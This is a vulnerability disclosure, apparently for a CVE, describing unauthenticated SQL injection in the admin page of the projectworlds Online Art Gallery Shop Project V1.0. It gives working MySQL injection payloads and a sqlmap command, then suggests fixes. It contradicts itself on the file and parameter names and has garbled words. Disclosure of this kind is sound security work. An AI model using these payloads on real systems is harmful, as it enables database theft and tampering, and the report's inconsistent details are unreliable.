# projectworlds.com Online Art Gallery Shop Project  V1.0 /admin/registration.php SQL injection

# Project OF AFFECTED PRODUCT(S)

- Online Art Gallery Shop Project

## Vendor Homepage

- projectworlds.com

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

Choco094late

## Vulnerable File

-/admin/adminHome.php

## VERSION(S)

- V1.0

## Software Link

- https://projectworlds.com/free-projects/php-projects/online-art-gallery-shop-project-in-php-advance/

# PROBLEM TYPE

## Vulnerability Type

- SQL injection

## Root Cause

- A SQL injection vulnerability was found in the '/admin/adminHome.php ' file of the 'Online Art Gallery Shop Project'. The reason for this issue is that attackers inject malicious code from the parameter 'fname‘ and use it directly in SQL queries without the need for appropriate cleaning or validation. This allows attackers to forge input values, thereby manipulating SQL queries and performing unauthorized operations.

## Impact

- Attackers can exploit this SQL injection vulnerability to achieve unauthorized database access, sensitive data leakage, data tampering, comprehensive system control, and even service interruption, posing a serious threat to system security and business continuity.

# DESCRIPTION

- During the security review of "Online Art Gallery Shop Project",I discovered a critical SQL injection vulnerability in the "/admin/adminHome.php " file. This vulnerability stems from insufficient user input validation of the 'fname' parameter, allowing attackers to inject malicious SQL queries. Therefore, attackers can gain unauthorized access to databases, modify or delete data, and access sensitivefnamermation. Immediate remedial measures are needed to ensure system security and protect data integrity.

# No login or authorization is required to exploit this vulnerability

# Vulnerability details and POC

## Vulnerability lofnameion:

- 'fname' parameter

## Payload:

```makefile
---
Parameter: social_facebook (POST)
    Type: boolean-based blind
    Title: MySQL RLIKE boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause
    Payload: social_facebook=www.facebook.com/art_gallery_rkrathod' RLIKE (SELECT (CASE WHEN (2051=2051) THEN 0x7777772e66616365626f6f6b2e636f6d2f6172745f67616c6c6572795f726b726174686f64 ELSE 0x28 END))-- dSWg

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: social_facebook=www.facebook.com/art_gallery_rkrathod' AND EXTRACTVALUE(1304,CONCAT(0x5c,0x716b707671,(SELECT (ELT(1304=1304,1))),0x716a786b71))-- IAlZ

    Type: time-based blind
    Title: MySQL >= 5.0.12 RLIKE time-based blind
    Payload: social_facebook=www.facebook.com/art_gallery_rkrathod' RLIKE SLEEP(5)-- dWEw
---
```

## The following are screenshots of some specificfnamermation obtained from testing and running with the sqlmap tool:

```bash
    sqlmap -u "http://10.20.33.16/admin/adminHome.php" --data="social_facebook=www.facebook.com%2Fart_gallery_rkrathod" --dbs
```


![](./assets/1.png)



# Suggested repair

1. **Use prepared statements and parameter binding:**
   Preparing statements can prevent SQL injection as they separate SQL code from user input data. When using prepare statements, the value entered by the user is treated as pure data and will not be interpreted as SQL code.

2. **Input validation and filtering:**
   Strictly validate and filter user input data to ensure it conforms to the expected format.

3. **Minimize database user permissions:**
   Ensure that the account used to connect to the database has the minimum necessary permissions. Avoid using accounts with advanced permissions (such as' root 'or' admin ') for daily operations.

4. **Regular security audits:**
   Regularly conduct code and system security audits to promptly identify and fix potential security vulnerabilities.
****

![](./assets/2.png)

